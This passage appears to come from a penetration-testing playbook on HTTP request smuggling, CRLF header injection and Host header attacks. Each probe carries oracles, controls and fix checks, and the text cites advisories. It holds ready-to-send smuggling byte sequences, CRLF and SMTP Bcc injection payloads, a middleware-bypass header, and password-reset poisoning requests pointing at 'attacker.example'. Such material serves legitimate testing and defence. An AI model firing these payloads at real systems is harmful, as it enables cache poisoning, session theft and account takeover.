- Affected: HAProxy 2.6 through 3.3.5 with `USE_QUIC=1`. Fixed: 3.3.6 / 3.2.15 / 3.0.19 / 2.8.20 / 2.6.25.
- Precondition: `http-reuse always` in the backend (default is `http-reuse safe`, which prevents it).
- Probe: H3 `POST` with `content-length: N`, `end_stream=False`; then a raw QUIC-layer `send_stream_data(stream_id, b"", end_stream=True)` â€” **not** the H3-layer API, which emits H3 DATA framing bytes and defeats the fast path.
- Oracle: ~50 % of subsequent requests return `400` (the victim's headers eaten as body); with `N` calibrated to the victim's header-block length, the victim's request is parsed as attacker-controlled content.
- Positive control: the same sequence with `end_stream=True` on the headers call (legitimate empty body) must return `200` and leave the pool clean.
- Kill: the H3 layer validates `data_len` against `content-length` on a standalone FIN (patched `h3_check_body_size` on the fast path). Observation: H3 request with `content-length: 5` and a zero-byte FIN returns `H3_MESSAGE_ERROR`/`RST_STREAM`, not `200`.
- Source: [r3verii.github.io/cve/2026/04/14/haproxy-h3-standalone-fin-smuggling.html](https://r3verii.github.io/cve/2026/04/14/haproxy-h3-standalone-fin-smuggling.html), 2026-04-14.

**(b) HTTP/3 connection contamination / coalescing.** H3 clients coalesce a connection to a second origin when the certificate covers both (`ORIGIN` frame, RFC 9114 Â§3.3). A desync or credential mix-up then crosses origins. Kettle calls this out as an exception to "HTTP/2+ is safe" (VERIFIED, 2025 paper: "there's always exceptions â€” like CVE-2023-32731 and HTTP/3 connection contamination"). **No public, reproducible probe with a named affected product was found in this run.** Status: research-stage, **UNVERIFIED** as an exploitable class. The question to settle before writing a row: does the target's H3 front end honour `ORIGIN` coalescing across certificate SANs, and can a request on the coalesced connection reach the second origin's authority? Until answered, emit no probe.

**(c) HTTP/3 as a *mitigation bypass*.** Where the edge speaks H3 to the browser and H1 upstream, every H1 desync in Â§1.3 still applies; H3 changes nothing upstream. Kettle's recommendation (VERIFIED) is upstream HTTP/2, not client-side H3.

**Source (b/c).** [portswigger.net/research/http1-must-die](https://portswigger.net/research/http1-must-die) 2025-08-06; RFC 9114 Â§3.3 â€” [httpwg.org/specs/rfc9114.html](https://httpwg.org/specs/rfc9114.html).

### 1.4 Wire-format appendix (copy-paste probes)

All use `\r\n`; `PRESERVE` means the client must not rewrite framing headers.

| ID | Bytes |
|---|---|
| W-01 | `POST / HTTP/1.1` + `Host: T` + `Content-Length: 4` + `Transfer-Encoding: chunked` + blank + `5c\r\nGPOST / HTTP/1.1\r\nHost: T\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n` |
| W-02 | `POST / HTTP/1.1` + `Host: T` + `Transfer-Encoding: chunked` + blank + `5;\r\nx=y\r\n0\r\n\r\n` (bare semicolon chunk extension) |
| W-03 | `POST / HTTP/1.1` + `Host: T` + `Transfer-Encoding: chunked` + blank + `5;x\nzz\r\nx=y\r\n0\r\n\r\n` (CVE-2025-55315 shape) |
| W-04 | `POST / HTTP/1.1` + `Host: T` + `Content-Length: 6` + `Transfer-Encoding: chunked` + blank + `0\r\n\r\nG` |
| W-05 | `GET /<static> HTTP/1.1` + `Host: T` + `Foo: bar` + ` Content-Length: 23` + blank + `GET /<marker> HTTP/1.1` + `X: y` (leading-space CL = V-H) |
| W-06 | `GET /<gadget> HTTP/1.1` + `Host: T` + `Content-Length:` + newline + `7` + `GET /<marker> HTTP/1.1` + `X: y` (0.CL) |
| W-07 | `GET / HTTP/1.1` + `Host: T` + `Upgrade: h2c` + `HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA` + `Connection: Upgrade, HTTP2-Settings` |
| W-08 | `GET / HTTP/1.1` + `Host: T` + `Transfer-Encoding: chunked` + blank + `0` + `Content-Length: 10` + `Host: internal.local` + `X-Forwarded-For: 1.1.1.1` (TE.TR) |
| W-09 | `GET /logout HTTP/1.1` + `Host: T` + `Expect: 100-continue` + `Content-Length: 291` |
| W-10 | `GET / HTTP/1.1` + `Host: T` + `Content-Length: 686` + `Expect: y 100-continue` |
| W-11 | `GET /<path>%20HTTP/1.1%0d%0aHost:%20T%0d%0a%0d%0aGET%20/%20HTTP/1.1%0d%0aX:%20y HTTP/1.1` + `Host: T` (proxy path CRLF injection, nginx `proxy_pass ...$uri`) |
| W-12 | `GET /%20HTTP/1.1%0d%0aExpect:%20asdf%0d%0aX:%20x HTTP/1.1` + `Host: T` (expects `417` if injectable) |

### 1.5 Which server / CDN pairs were vulnerable in 2025-2026

Only pairs with a named advisory or a researcher case study; the rest is structural exposure, not confirmed bugs.

| Front end | Back end / origin | Class | Status | Source + date |
|---|---|---|---|---|
| Akamai edge | Akamai edge (internal hop) | 0.CL/CL.0 via `OPTIONS` + obsolete line folding + `Expect` | **CVE-2025-32094**, platform-wide fix, no known exploitation | [Akamai advisory](https://www.akamai.com/newsroom/security-advisories/cve-2025-32094-http-request-smuggling) 2025-08-06 |
| Akamai edge | customer origin | CL.0 via obfuscated `Expect` | fixed 2025; 74 bounties / $221k | [HTTP/1.1 must die](https://portswigger.net/research/http1-must-die) 2025-08-06 |
| Akamai edge | customer origin | invalid chunk size forwarded with surplus bytes | **CVE-2025-66373**, fixed 2025-11-17 | [Akamai blog](https://www.akamai.com/blog/security/cve-2025-66373-http-request-smuggling-chunked-body-size) 2025-12-02 |
| Cloudflare edge | Cloudflare internal | H2.0 desync, cache poisoning to 24M sites | patched in hours, $7,000 | [HTTP/1.1 must die](https://portswigger.net/research/http1-must-die) 2025-08-06 |
| Netlify CDN | customer site | CL.0 via vanilla `Expect`, RQP across all Netlify sites | fixed shortly after report; no bounty | same, 2025-08-06 |
| **AWS ALB** | **IIS** | H-V (`Xost:`) â†’ header smuggling; CL.TE blocked by Desync Guardian, H2.TE bypass | **not patched by design**; mitigate with `routing.http.drop_invalid_header_fields.enabled=true` and `routing.http.desync_mitigation_mode=strictest` | same, 2025-08-06 |
| Imperva | customer origin | chunk extension (bare `;`) | patched 2025-08 | [Imperva blog](https://www.imperva.com/blog/smuggling-requests-with-chunked-extensions-a-new-http-desync-trick) 2025-08-21 |
| any proxy | **Kestrel / ASP.NET Core** | `TERM.EXT`: `\n` inside chunk extension | **CVE-2025-55315**, CVSS 9.9, fixed 2025-10-14 servicing | [Praetorian](https://www.praetorian.com/advisories/aspnet-core-kestrel-request-smuggling) 2026-04-29; [NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-55315) |
| any proxy | **Apache Traffic Server** | origin connection reused while body owed (`Expect`, `Content-Length`) | **CVE-2025-31699** (8.9), **CVE-2025-55702** (8.7); fixed 9.2.16/10.1.5/10.2.1 | [ATS advisory](https://trafficserver.apache.org/security-2026-10.html) 2026-10 |
| any proxy | **Apache Traffic Server** | `HEAD` with `Content-Length`/`Transfer-Encoding`; malformed `302` with TE carve-out | **CVE-2026-111809**, **CVE-2026-111816** (9.3); same fix | same, 2026-10 |
| **HAProxy (QUIC front end)** | any | H3 standalone-FIN body truncation | **CVE-2026-33555**; fixed 3.3.6/3.2.15/3.0.19/2.8.20/2.6.25; needs `http-reuse always` | [r3verii](https://r3verii.github.io/cve/2026/04/14/haproxy-h3-standalone-fin-smuggling.html) 2026-04-14 |
| **nginx** (`proxy_pass http://backend$uri`) | any | CRLF request injection/splitting via path | **config-dependent, live**; no CVE (a configuration class) | [CRLF-Powered Desync](https://portswigger.net/research/crlf-powered-desync-attacks) 2026-08-05 |
| any proxy | **cpp-httplib â‰¤ 0.22.0** | trailer merge â†’ header smuggling | **CVE-2025-53628**, fixed 0.23.0 | [GHSA](https://github.com/yhirose/cpp-httplib/security/advisories/GHSA-j6p8-779x-p5pw) 2025-07-10 |
| nginx / Akamai / CloudFront / Fastly | any | **structural**: no upstream HTTP/2, so every H1 desync class applies | not a bug; architectural exposure | [HTTP/1.1 must die](https://portswigger.net/research/http1-must-die) 2025-08-06 |

### 1.6 Proving without harming

1. **Prefix-only.** The smuggled prefix is always `GET /<32-hex-random>` or `HEAD /<random>` â€” never `POST`, never an authenticated path. A prefix that cannot change state cannot damage a victim.
2. **Self-victim.** The "victim" request is your own, on your own socket, carrying a per-request marker in a header *and* in the path. If the marker comes back, the boundary was not shifted.
3. **Two-request cap per connection.** If the second request does not show the shift, close the socket. RQP needs many requests and is therefore out of bounds on production (SM-11).
4. **Byte accounting over vibes.** Before filing, compute how many bytes the first response consumed and compare with the baseline. A response swap with no byte accounting is a guess.
5. **Abort conditions**: any foreign session cookie, any response body naming another user, any 5xx storm, any cache HIT on the probe URL after the test. Then stop, purge the cache key, and report the incident.
6. **Cache keys are contaminated by design.** Every smuggling probe URL carries a unique cache-buster; after testing, request the URL with `Cache-Control: no-cache` and confirm `CF-Cache-Status: BYPASS`/`X-Cache: MISS`.

---


---

## 2. Header injection / CRLF

### 2.1 Status of response splitting in 2025-2026

Response splitting is **alive** but has migrated: raw `\r\n` in a reflected header value is rare in modern frameworks, while the same primitive now shows up (a) inside proxies that decode the *request path* and re-emit it as an upstream request line, and (b) in mail libraries where the injected object is an SMTP conversation rather than an HTTP response.

Kettle's framing is the useful mental model and is quoted by the 2026 paper: HTTP/1.1's line-based framing plus "the ordered association of requests to responses on persistent connections" is what makes the technique damaging, "particularly when the requests pass through a shared cache" (VERIFIED, RFC 9112 Â§11.1). RFC 9112 Â§11.1 also names the standard failure of naive defences: filtering `%0D`/`%0A` "assumes the application server is only performing URI decoding rather than more obscure data transformations".

Stacey's 2026 paper is blunt about the severity shift (VERIFIED, [CRLF-Powered Desync Attacks](https://portswigger.net/research/crlf-powered-desync-attacks), 2026-08-05): "HTTP Header Injection is severely underestimated. Forget open redirects or Cross-Site Scripting and instead, embrace the catastrophic potential of the CRLF-Powered Desync Worm." The mechanism that makes it a desync: when `$uri` appears in `proxy_pass`, nginx URL-decodes the path *before* use, so `%0d%0a` becomes a real CRLF in the request nginx forwards upstream â€” full control of the upstream request structure.

```
# nginx.conf
http {
  upstream backend { server backend.internal.com:8000; }
  server {
    location / {
      proxy_pass http://backend$uri;
    }
  }
}
```

(VERIFIED, same paper â€” the vulnerable directive form is `proxy_pass http://backend$uri;`, i.e. a URI part is present in `proxy_pass`.)

### 2.2 CRLF contexts and their sinks

| Context | Sink | What the injected CRLF buys | Status |
|---|---|---|---|
| `Location` | redirect target built from a parameter | response splitting â†’ arbitrary second response, cache poisoning | classic; framework-dependent |
| `Set-Cookie` | cookie value reflected from input | inject `SameSite`/`Domain`/`Path`, extra cookies (cookie tossing) | live; Stacey's "Cookie Tossing â€” TikTok" case |
| custom response header | trace ids, request ids, debug headers | header injection, response splitting, masked-header smuggling | live (Stacey: `x-req-id` reflection) |
| `Content-Disposition: filename=` | download filename from user input | inject headers into the download response | live where filenames are unsanitised |
| request path â†’ upstream request line | proxy that decodes `%0d%0a` in `$uri` | **request** splitting/smuggling (not response) | live, config-dependent (nginx) |
| cookie value â†’ upstream path | session cookie echoed into a path | request splitting from a cookie | live (Stacey, payment provider case) |
| SMTP headers | `To`/`From`/`Subject`/custom headers built from input | add `Bcc:`, rewrite body, inject SMTP commands | live, library-specific (Â§2.4) |
| log lines | any logged input | forge log entries, break log parsers | live, universal (Â§2.5) |

### 2.3 The rows

#### HI-01 â€” CRLF in the request path decoded by an upstream proxy (request splitting)

**Situation.** nginx (or a similar proxy) with a URI part in `proxy_pass`, or any proxy that decodes the request path before forwarding.
**Mistake.** The proxy decodes `%0d%0a` in the path, so the decoded bytes terminate the upstream request line and start attacker-chosen header lines or a second request.

**Probe.** Three escalating payloads, each URL-encoded once (the proxy decodes it):

1. Syntax probe â€” inject an invalid header, expect a framing error from the origin:
   `GET /%20HTTP/1.1%0d%0aContent-Length:%20X%0d%0aX:%20x HTTP/1.1` + `Host: TARGET`
2. Version probe â€” inject a bogus version, expect `505`:
   `GET /%20HTTP/1.1%0d%0aFoo:%20bar%0d%0a HTTP/13.37` â†’ `505 Version Not Supported`
3. Splitting probe â€” inject a full second request:
   `GET /%20HTTP/1.1%0d%0aHost:%20TARGET%0d%0aConnection:%20keep-alive%0d%0a%0d%0aTRACE%20/%20HTTP/1.1%0d%0aX:%20x HTTP/1.1`

**Oracle (vulnerable).** (1) gives `400` *from the origin*, not the proxy, and the error body names the injected header or length; (2) gives `505`; (3) gives two (or more) responses for one request, the second being the `TRACE` reply or a `405`. Stacey's telecom case produced `200 OK` + `Allow: OPTIONS, GET` twice plus a JSON token body from an internal service.
**Oracle (absent).** `404`/`400` from the **proxy** with no evidence the injected bytes were parsed: the injected header never appears in an error message, and the response is byte-identical to the baseline request with a random `%20X` suffix.

**Positive control.** `GET /%20X HTTP/1.1` (encoded space, no CRLF) must return the *baseline* response for the route â€” proving the proxy decodes the path at all. If `%20` is not decoded, `%0d%0a` will not be either, and the row closes on "proxy does not decode".

**Kill mechanism.** The proxy forwards the raw, still-encoded path (no decode before `proxy_pass`), or rejects `%0d`/`%0a` in the URI with `400`. Observation: the `%20` control returns the baseline, the `%0d%0aContent-Length:%20X` probe returns `400` from the proxy with no header echo, and the origin log shows the literal `%0d%0a` string in the path.

**Source.** [portswigger.net/research/crlf-powered-desync-attacks](https://portswigger.net/research/crlf-powered-desync-attacks) 2026-08-05 (Â§Request Header Injection, Â§Detection); nginx `proxy_pass` URI semantics â€” [nginx.org/en/docs/http/ngx_http_proxy_module.html](https://nginx.org/en/docs/http/ngx_http_proxy_module.html) (accessed 2026-11-27).

---

#### HI-02 â€” CRLF in a reflected response header (response splitting)

**Situation.** A parameter echoed into `Location`, `Set-Cookie`, or a custom header without encoding.
**Mistake.** The value is concatenated into the header line, so CRLF ends the header block and the rest becomes a body/second response.

**Probe.** Incremental, minimal-harm, on a redirect endpoint:

1. `?next=/x%0d%0aX-Inj:%20yes` â†’ look for a literal `X-Inj: yes` header in the response.
2. `?next=/x%0d%0a%0d%0a<html>INJ</html>` â†’ look for the body to contain `INJ` *outside* the normal page.
3. Only then attempt a full second response (`%0d%0a%0d%0aHTTP/1.1%20200%20OK...`).

**Oracle (vulnerable).** (1) the response carries the literal `X-Inj` header; (2) the response body starts with the injected HTML before the real body; (3) two status lines arrive for one request.
**Oracle (absent).** The value arrives percent-encoded (`%0d%0a` literal) or stripped; no synthetic header appears; the body contains the encoded text, not a parsed header.

**Positive control.** The same parameter with a benign marker (`?next=/x%0d%0aX-Inj:%20yes` vs `?next=/xMARKER`) â€” if the *benign* marker reflects in the body/Location but the CRLF variant is neutralised, the reflection exists and only the CRLF is filtered. Without the benign reflection, the endpoint does not reflect at all and the row closes on non-reflection.

**Kill mechanism.** The framework's header API rejects CR/LF in values (most modern frameworks do: Node `setHeader` throws `ERR_INVALID_CHAR`; Go's `net/http` strips; Java's `setHeader` does not, but Tomcat rejects). Observation: a `500` with `ERR_INVALID_CHAR`-class message, or the value arrives encoded, and the benign-marker control still reflects.

**Source.** RFC 9112 Â§11.1 (2022-06); [portswigger.net/research/crlf-powered-desync-attacks](https://portswigger.net/research/crlf-powered-desync-attacks) 2026-08-05 (response header injection, cookie tossing, XSS-on-a-redirect).

---

#### HI-03 â€” CRLF in `Content-Disposition: filename`

**Situation.** Download/serve endpoints that build the filename from user input.
**Mistake.** The filename is concatenated into the header, so a quote-plus-CRLF escapes into arbitrary headers.

**Probe.** `GET /download?file=report%22%0d%0aX-Inj:%20yes%0d%0a%22.pdf HTTP/1.1` â€” the `%22` (`"`) closes the quoted string first, then CRLF starts a new header.

**Oracle (vulnerable).** Response contains `X-Inj: yes` as a real header; or `Content-Disposition` appears twice; or the body is replaced by injected content.
**Oracle (absent).** `Content-Disposition` shows the quote/CRLF percent-encoded or replaced (`_`), one header only.

**Positive control.** `?file=report.pdf` must return the baseline download with a well-formed `Content-Disposition`; then `?file=rep%22ort.pdf` (quote, no CRLF) must show whether the quote survives â€” if the quote is already sanitised, CRLF cannot escape.

**Kill mechanism.** Filename is sanitised to an allowlist and re-quoted (`filename*=UTF-8''â€¦` RFC 5987 form is not injectable when built from an encoded value). Observation: quote and CRLF both arrive encoded, single `Content-Disposition`.

**Source.** RFC 6266 Â§4.3 (`filename*` and quoting rules) â€” [rfc-editor.org/rfc/rfc6266](https://www.rfc-editor.org/rfc/rfc6266); technique catalogue: [portswigger.net/web-security/request-smuggling](https://portswigger.net/web-security/request-smuggling) (CRLF injection into header contexts, accessed 2026-11-27). The specific `filename` sink is **INFERRED** as a class from RFC 6266's quoting rules; no 2024-2026 CVE was verified for it in this run.

---

#### HI-04 â€” SMTP header injection (mail)

**Situation.** Any feature that emails a user-supplied value: contact forms, invite flows, password reset with a "your name" field, ticketing.
**Mistake.** The value is concatenated into a header (or into `MAIL FROM`/`RCPT TO`) after only stripping `\r\n` pairs, so a bare `\r` or `\n` â€” or a quoted-string local part â€” injects a header or an SMTP command.

Verified 2026 cases, both instructive because they show the two different failure modes:

- **Symfony Mime `Address` (CVE-2026-45067, fixed 5.4.52 / 6.4.40 / 7.4.12 / 8.0.12).** The constructor "accepts email addresses whose local-part â€¦ is an RFC-5322 *quoted string* containing raw `\r\n` bytes, e.g. `"x\r\nBcc: attacker@evil"@example.com`". The address is later emitted verbatim into rendered headers **and** into `MAIL FROM:<...>`/`RCPT TO:<...>`, "turning the embedded CRLF into a new mail header and/or a new SMTP command."
- **CakePHP `SmtpTransport`/`MailTransport` (CVE-2026-119417, â‰¤ 5.4.3).** Strips only CRLF *pairs*, so a bare CR or LF survives; an attacker controlling custom headers via `Message::setHeaders()`/`addHeaders()` can "insert a bare CR or LF to inject headers like Bcc". This is explicitly "an incomplete fix for CVE-2026-77634".

**Probe.** Two payload families, because filters differ:

1. CRLF pair in a name field: `name=Alice%0d%0aBcc:%20attacker@example.org`
2. Bare LF / bare CR: `name=Alice%0aBcc:%20attacker@example.org` and `name=Alice%0dBcc:%20attacker@example.org`
3. Quoted-string local part: `email=%22x%0d%0aBcc:%20attacker@example.org%22@example.com`

**Oracle (vulnerable).** The delivered message (fetch it from a mailbox you control) contains a `Bcc:` header, or is delivered to the injected address, or the `MAIL FROM` line in the SMTP transcript is split. The *only* reliable oracle is the received message or the SMTP session log â€” an HTTP `200` proves nothing.
**Oracle (absent).** The received message contains the literal text (`Bcc:` as body text, quoted), no extra recipient, and the SMTP transcript shows one `MAIL FROM`/`RCPT TO`.

**Positive control.** Send the same form with a benign marker in the same field (`name=AliceMARKER`) and confirm it appears in the *received* message body. If the marker never arrives, the mail path is asynchronous/queued elsewhere and the injection oracle is unobservable; record `INCONCLUSIVE`.

**Kill mechanism.** The library rejects any address/value containing CR or LF (Symfony's fix: "The `Address` constructor now rejects addresses containing line breaks"), or the transport builds headers from a structured API that cannot represent a line break. Observation: the request is rejected with a validation error, and the benign marker still arrives.

**Source.** [symfony.com/blog/cve-2026-45067-â€¦](https://symfony.com/blog/cve-2026-45067-email-header-smtp-command-injection-via-crlf-in-symfony-component-mime-address) 2026-05-20; [vulncheck.com/advisories/cakephp-through-5.4.3-â€¦](https://www.vulncheck.com/advisories/cakephp-through-5.4.3-email-header-injection-via-bare-cr-lf-in-smtptransport-and-mailtransport) 2026-10-30 (CVE-2026-119417, CVSS 6.3); OWASP WSTG mail-injection test â€” [wstg.owasp.org](https://wstg.owasp.org/) (accessed 2026-11-27).

> **Safety.** Send to addresses you control only. An injected `Bcc:` to a third party is unsolicited mail from the target's domain â€” a real-world harm, not a proof.

---

#### HI-05 â€” Log injection (CWE-117)

**Situation.** Any input that reaches an access/error log unsanitised â€” user agents, paths, referers, form fields in error paths.
**Mistake.** The logged value contains CR/LF (or ANSI escapes), so it creates fabricated log entries or breaks the parser that ingests them.

**Probe.** `GET /<marker>%0a2026-01-01%2000:00:00%20INFO%20User%20logged%20out%3dbadguy HTTP/1.1`, plus a bare-`\r` variant and an ANSI variant (`%1b[2J%1b[2K`) to test terminal-level injection.

**Oracle (vulnerable).** The log sink (your own read of the target's log output, or the target's log-viewer UI, or a downstream SIEM feed the owner shows you) contains a *second* line that looks like a genuine entry with a forged timestamp/level.
**Oracle (absent).** One log line, with `\n` escaped as `\n`/`\\n` or the value URL-encoded.

**Positive control.** Submit a benign marker (`/<marker>`) and confirm it appears in the same log stream. Without that, you are looking at a log you cannot read, and the row is `INCONCLUSIVE`.

**Kill mechanism.** The logger encodes control characters (structured logging, JSON logs, or `%0a`â†’`\\n` escaping) before writing. Observation: the forged-timestamp line never appears as its own line, and the marker appears inside a single quoted/encoded field.

**Source.** CWE-117 (log forging; last modified 2025-12-11) â€” [cwe.mitre.org/data/definitions/117.html](https://cwe.mitre.org/data/definitions/117.html). Note: this run found no 2024-2026 CVE tying log injection to a named product; the class evidence is the CWE entry plus the standard Demonstrative Example (`twenty-one%0a%0aINFO:+User+logged+out%3dbadguy`). Treat product-specific impact as **UNVERIFIED**.

### 2.4 How CDNs normalise headers (what survives to the origin)

Verified behaviours worth knowing before you design a header-injection probe:

- **Cloudflare** includes `x-forwarded-host`, `x-host`, `x-forwarded-scheme`, `x-original-url`, `x-rewrite-url` and `forwarded` in the **default cache key** (VERIFIED, [Cache Keys](https://developers.cloudflare.com/cache/how-to/cache-keys/), accessed 2026-11-27). Two consequences: (a) those headers are *keyed*, so they are poor cache-poisoning vectors on Cloudflare by default; (b) a request that varies them gets a distinct cache entry, which is a ready-made cache-buster.
- **Cloudflare `CF-Cache-Status`** distinguishes `HIT`, `MISS`, `BYPASS` (eligible but origin said no), `DYNAMIC` (not eligible at request time), `EXPIRED`, `STALE`, `REVALIDATED`, `UPDATING`, `NONE/UNKNOWN` (VERIFIED, [cache responses](https://developers.cloudflare.com/cache/concepts/cache-responses/), accessed 2026-11-27). `BYPASS` is *not* a hit â€” a common mis-read that turns a non-finding into a "poisoned" claim.
- **Fastly** exposes cache state only when you ask: send `Fastly-Debug: 1` to get `Fastly-Debug-Path`, `Fastly-Debug-TTL` and `Surrogate-Key`; `X-Cache` and `X-Served-By` are always present (VERIFIED, [Checking cache](https://www.fastly.com/documentation/guides/full-site-delivery/caching/checking-cache), accessed 2026-11-27).
- **CloudFront**'s default cache key is only the distribution domain plus the URL path â€” **no query string, no headers, no cookies** â€” and `OPTIONS` is keyed separately from `GET`/`HEAD` (VERIFIED, [Understand the cache key](https://docs.aws.amazon.com/AmazonCloudFront/latest/DeveloperGuide/understanding-the-cache-key.html), accessed 2026-11-27).
- **Azure Front Door** strips `Content-Length`, `Transfer-Encoding`, `Accept`, `Accept-Charset`, `Accept-Language` and `Vary` from requests to the origin when caching is enabled, and removes `Set-Cookie` from cacheable responses (VERIFIED, [Front Door caching](https://learn.microsoft.com/en-us/azure/frontdoor/front-door-caching), accessed 2026-11-27). A smuggling probe that relies on `Transfer-Encoding` surviving to the origin is therefore untestable behind Front Door caching.

**INFERRED, not source-confirmed:** none of these docs state how each CDN handles a *duplicate* header or an obs-fold line. Kettle's V-H/H-V method (SM-03, Â§1.2) is the way to measure it empirically per target rather than assume.

---

## 3. Host header

### 3.1 The sink taxonomy

PortSwigger's taxonomy is the one the recipes should encode (VERIFIED, [Host header attacks](https://portswigger.net/web-security/host-header), accessed 2026-11-27): password reset poisoning, web cache poisoning, classic server-side vulns (SQLi in the header), authentication bypass, virtual-host brute force, routing-based SSRF, and connection-state attacks. The exploitation page adds the crucial primitive set (VERIFIED, [exploiting](https://portswigger.net/web-security/host-header/exploiting)):

- **Absolute-URL request line** vs `Host`: `GET https://vulnerable-website.com/ HTTP/1.1` + `Host: bad-stuff-here`. RFC 9112 says the request line wins for routing; in practice implementations differ.
- **Duplicate `Host`**, and **obs-fold** (`Host: bad-stuff-here` + newline + ` Host: vulnerable-website.com`) to slip past duplicate-header validation.
- **Override headers**: `X-Forwarded-Host` (de facto standard), `X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`, `Forwarded`.
- **Non-numeric port**: `Host: vulnerable-website.com:bad-stuff-here` â€” validation may check only the hostname.
- **Malformed request line â†’ SSRF**: `GET @private-intranet/example HTTP/1.1` against a proxy that prefixes `http://backend-server`, producing `http://backend-server@private-intranet/example` (userinfo trick).
- **Connection-state attacks**: validation done only on the first request of a connection; routing decisions assumed stable per connection.

Concrete 2024-2026 evidence that this is live, not textbook:

- **Next.js Server Actions SSRF (CVE-2024-34351, fixed 14.1.1).** The app server built an internal fetch from the attacker-controlled `Host`, giving full-read SSRF. (VERIFIED via [CVE record](https://www.cve.org/CVERecord?id=CVE-2024-34351), 2024-05-09; technical detail from the advisory description.)
- **Next.js middleware bypass (CVE-2025-29927).** Not a Host bug, but it belongs in the same playbook because it is a *header* that grants privilege: `x-middleware-subrequest: middleware` (or `middleware:middleware:middleware:middleware:middleware` on 15.x to hit `MAX_RECURSION_DEPTH=5`) skips middleware entirely. Affected: <12.3.5, <13.5.9, <14.2.25, <15.2.3. (VERIFIED, [Datadog Security Labs](https://securitylabs.datadoghq.com/articles/nextjs-middleware-auth-bypass/), 2025-03-28.)
- **X-Original-URL / X-Rewrite-URL.** Framework/proxy support for these lets a client override the path used for authorisation while the actual request line stays on an allowed path. This run found no 2024-2026 CVE; the class is documented by scanner vendors (Acunetix "URL rewrite vulnerability") and is **INFERRED** as live risk, config-dependent.

### 3.2 Per-framework precedence (what actually reads which header)

| Stack | What decides the "host" | Gotcha | Source |
|---|---|---|---|
| **Django** | `ALLOWED_HOSTS` (default `[]`), matched against `request.get_host()`, which uses `X-Forwarded-Host` **only if** `USE_X_FORWARDED_HOST=True` | Validation applies only via `get_host()`; code reading `request.META['HTTP_HOST']` bypasses it entirely. `'*'` matches anything. `DEBUG=True` + empty list â†’ `['.localhost','127.0.0.1','[::1]']` | [Django 5.2 settings](https://docs.djangoproject.com/en/5.2/ref/settings/#allowed-hosts) (accessed 2026-11-27) |
| **Rails** | `ActionDispatch::HostAuthorization` middleware, `config.host_authorization`; default response `403` | `exclude:` lets paths opt out; `ALLOWED_HOSTS_IN_DEVELOPMENT = [".localhost", ".test", 0.0.0.0/0, ::/0]` means a dev-mode app accepts *any* IP-literal Host | [api.rubyonrails.org](https://api.rubyonrails.org/classes/ActionDispatch/HostAuthorization.html) (accessed 2026-11-27) |
| **Spring** | `ForwardedHeaderFilter` (opt-in) rewrites the request from `Forwarded` or `X-Forwarded-*`, **and removes those headers**; `removeOnly` mode removes without using | Docs: forwarded headers "are intended to be set by trusted proxies and never allowed in from the outside"; a proxy at the edge of trust "must reset both" `Forwarded` and `X-Forwarded-*`. If the filter is absent, `X-Forwarded-Host` is inert for Spring's own URL building â€” but any library reading it directly is not | [Spring Web MVC filters](https://docs.spring.io/spring-framework/reference/web/webmvc/filters.html) (accessed 2026-11-27) |
| **Express** | `trust proxy` (default `false`). When `true`, `req.hostname` comes from `X-Forwarded-Host`; `req.ip`/`req.ips` from `X-Forwarded-For` left-most | Docs warn: "it may be possible for the client to provide any value" if the last proxy does not overwrite `X-Forwarded-For`, `X-Forwarded-Host`, `X-Forwarded-Proto`. Numeric mode counts hops from the right â€” multiple paths of different lengths break it | [expressjs.com/guide/behind-proxies](https://expressjs.com/en/guide/behind-proxies.html) (accessed 2026-11-27) |
| **Next.js** | `Host` used for absolute URLs / Server Action fetch origin | CVE-2024-34351 (SSRF, <14.1.1); `x-middleware-subrequest` auth bypass CVE-2025-29927 | [CVE-2024-34351](https://www.cve.org/CVERecord?id=CVE-2024-34351) 2024-05-09; [Datadog](https://securitylabs.datadoghq.com/articles/nextjs-middleware-auth-bypass/) 2025-03-28 |
| **nginx** | `$host` = host name from the **request line**, else `Host` header, else `server_name`; `$http_host` = the raw `Host` header | If absolute-URL requests are accepted, `$host` takes the request-line authority â€” so a `Host`-based allowlist can be bypassed by putting the allowed name in `Host` and the real target in the request line (or vice versa). `$http_host` preserves the port and any junk | [ngx_http_core_module embedded variables](https://nginx.org/en/docs/http/ngx_http_core_module.html) (accessed 2026-11-27) |
| **AWS ALB** | Routes on `Host`; header validation configurable | `routing.http.drop_invalid_header_fields.enabled=true` and `routing.http.desync_mitigation_mode=strictest` are the documented mitigations for the unpatched H-V issue (see Â§1.5) | [HTTP/1.1 must die](https://portswigger.net/research/http1-must-die) 2025-08-06 |

**Reading the table as a probe plan.** The precedence question is always "which value does the *authorisation* code see, and which does the *routing* code see?" Three probe shapes answer it:

1. `Host: allowed.example` + request line `GET https://internal.example/ HTTP/1.1` (routing vs authz disagreement).
2. `Host: allowed.example` + `X-Forwarded-Host: internal.example` (does the framework prefer the override?).
3. `Host: allowed.example:8080` + `X-Forwarded-Host: allowed.example` (does the port participate in the key/validation?).

### 3.3 The rows

#### HH-01 â€” Password-reset poisoning (absolute-URL sink)

**Situation.** "Forgot password" flow that emails a link built from the request host.
**Mistake.** The reset URL is assembled from `Host` (or `X-Forwarded-Host`) instead of a configured base URL, so the token is delivered to an attacker-controlled domain.

**Probe.** Request a reset for your *own* account, with three variants (one per request, note which one changes the emailed link):

```
POST /forgot-password HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

email=tester%40example.org
```

then repeat with `Host: attacker.example`, then with `Host: TARGET` + `X-Forwarded-Host: attacker.example`, then with `Host: TARGET` + `X-Forwarded-Host: attacker.example` + `X-Forwarded-Proto: https` (proto often gates the link).

**Oracle (vulnerable).** The email you receive contains a link whose authority is `attacker.example` (or the request to your listener arrives with the token). That email is the oracle â€” a `200` from the POST is not.
**Oracle (absent).** The link's authority is the canonical site regardless of `Host`/`X-Forwarded-Host`; the token is only ever sent to your mailbox.

**Positive control.** Confirm the reset mail actually sends and lands (benign request first). If no mail arrives, the flow is async/queued or rate-limited, and the row is `INCONCLUSIVE` â€” do not file on "the Host header was reflected in the HTML".

**Kill mechanism.** The link is built from a configured `BASE_URL`/`SERVER_NAME`, or the app validates `Host` against an allowlist (Django `ALLOWED_HOSTS`, Rails `HostAuthorization`) *and* the mail path uses the validated value. Observation: link authority is canonical across all four variants, and a bogus `Host` gets `400`/`403` before the mail is queued.

